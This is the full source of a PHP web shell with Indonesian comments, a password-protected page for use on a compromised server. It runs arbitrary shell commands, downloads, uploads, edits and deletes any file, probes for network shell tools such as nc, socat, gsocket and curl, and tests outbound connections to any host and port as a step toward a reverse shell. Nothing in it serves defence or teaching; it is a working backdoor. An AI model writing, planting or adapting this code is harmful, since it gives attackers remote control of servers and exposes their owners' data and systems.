<?php
$PASS='pass'; session_start();
if(isset($_POST['p'])&&$_POST['p']===$PASS)$_SESSION['ok']=1;
if(empty($_SESSION['ok'])){echo '<body style="background:#111;color:#0f0;font-family:monospace;padding:40px"><form method=post><input name=p type=password placeholder=pass><button>go</button></form>';exit;}

$d = (isset($_GET['d']) && is_dir($_GET['d'])) ? realpath($_GET['d']) : getcwd();
$c = $_GET['c'] ?? '';
function h($s){return htmlspecialchars($s,ENT_QUOTES);}

// ===== HANDLER (sebelum output) =====
if(isset($_GET['dl']) && is_file($_GET['dl'])){
header('Content-Type: application/octet-stream');
header('Content-Disposition: attachment; filename="'.basename($_GET['dl']).'"');
readfile($_GET['dl']); exit;
}
if(isset($_POST['up']) && !empty($_FILES['f']['name'])){
move_uploaded_file($_FILES['f']['tmp_name'], $d.'/'.basename($_FILES['f']['name']));
header('Location: ?d='.urlencode($d)); exit;
}
if(isset($_POST['save'])){
file_put_contents($_POST['file'], $_POST['data']);
header('Location: ?d='.urlencode($d)); exit;
}
if(isset($_GET['rm'])){ @unlink($_GET['rm']); header('Location: ?d='.urlencode($d)); exit; }
if(!empty($_GET['mkdir'])){ @mkdir($d.'/'.basename($_GET['mkdir'])); header('Location: ?d='.urlencode($d)); exit; }
?>
<!doctype html><meta charset=utf-8>
<style>
body{background:#0d1117;color:#c9d1d9;font-family:Consolas,monospace;font-size:14px;padding:16px}
a{color:#58a6ff;text-decoration:none}a:hover{text-decoration:underline}
.box{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:10px;margin:8px 0}
pre{background:#161b22;border-left:3px solid #7ee787;padding:8px;overflow:auto;color:#a5d6ff}
input,button,textarea{background:#21262d;border:1px solid #30363d;color:#c9d1d9;padding:5px 8px;border-radius:4px;font-family:inherit}
button{background:#238636;border-color:#2ea043;color:#fff;cursor:pointer}button:hover{background:#2ea043}
table{width:100%;border-collapse:collapse}td{padding:4px 8px;border-bottom:1px solid #21262d}tr:hover{background:#161b22}
.dir{color:#ffa657;font-weight:bold}.ok{color:#7ee787}.no{color:#f85149}
.bar{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
</style>

<div class="box">
<b>📁</b> <span class="dir"><?=h($d)?></span>
<div class="bar">
<a href="?d=<?=urlencode(dirname($d))?>">⬆ up</a>
<a href="?tools=1&d=<?=urlencode($d)?>">🔧 tools</a>
<a href="?d=<?=urlencode($d)?>">🔄 refresh</a>
</div>
</div>

<div class="box">
<form method=post style="display:inline"><input name=cmd placeholder="command..." size=40><button>▶ exec</button></form>
<form method=post style="display:inline"><input name=rhost placeholder=ip size=14><input name=rport placeholder=port size=5><button>🔌 revtest</button></form>
</div>

<div class="box">
<form method=post enctype=multipart/form-data style="display:inline"><input type=file name=f><button name=up>⬆ upload</button></form>
<formmethod=get style="display:inline"><input name=mkdir placeholder=folder><input type=hidden name=d value="<?=h($d)?>"><button>＋ mkdir</button></form>
</div>

<?php
// ===== EXEC =====
if($c!=='') echo '<pre>$ '.h($c)."\n".h(shell_exec($c.' 2>&1')).'</pre>';

// ===== TOOLS =====
if(isset($_GET['tools'])){
  echo '<div class="box"><b>🔧 Tools</b><table>';
  foreach(['nc','ncat','netcat','socat','gsocket','bash','curl','wget','python3','perl'] as $t){
    $p=trim((string)shell_exec("which $t 2>/dev/null"));
    echo '<tr><td>'.h($t).'</td><td class="'.($p?'ok':'no').'">'.($p?h($p):'✗ NO').'</td></tr>';
  }
  echo '<tr><td>disabled_functions</td><td class="'.(ini_get('disable_functions')?'no':'ok').'">'.(ini_get('disable_functions')?:'none').'</td></tr>';
  echo '</table></div>';
}

// ===== REVERSE TEST =====
if(isset($_POST['rhost'])){
  $hh=$_POST['rhost']; $pp=(int)$_POST['rport'];
  $fp=@fsockopen($hh,$pp,$e,$s,3);
  echo '<pre>'.($fp?"<span class=ok>✓ CONNECT OK</span> $hh:$pp":"<span class=no>✗ FAIL</span> $hh:$pp ($s)").'</pre>';
  if($fp) fclose($fp);
}

// ===== FILE LIST =====
echo '<div class="box"><table>';
$items = scandir($d);
foreach($items as $f){
  if($f=='.'||$f=='..') continue;
  $p = $d.'/'.$f;
  if(is_dir($p)){
    echo '<tr><td><a class="dir" href="?d='.urlencode($p).'">📁 '.h($f).'</a></td><td></td></tr>';
  } else {
    $sz = filesize($p);
    echo '<tr><td><a href="?dl='.urlencode($p).'">📄 '.h($f).'</a></td>'
       . '<td style="text-align:right">'.$sz.' b '
       . '<a href="?d='.urlencode($d).'&edit='.urlencode($p).'" style="color:#ffa657">✎</a> '
       . '<a href="?rm='.urlencode($p).'&d='.urlencode($d).'" style="color:#f85149">✕</a></td></tr>';
  }
}
echo '</table></div>';

// ===== EDITOR =====
if(isset($_GET['edit']) && is_file($_GET['edit'])){
  $f = $_GET['edit'];
  echo '<div class="box"><b>✎ '.h(basename($f)).'</b>'
     . '<form method=post><input type=hidden name=file value="'.h($f).'">'
     . '<textarea name=data rows=15 style="width:100%;margin:8px 0">'.h(file_get_contents($f)).'</textarea>'
     . '<button name=save>💾 save</button></form></div>';
}
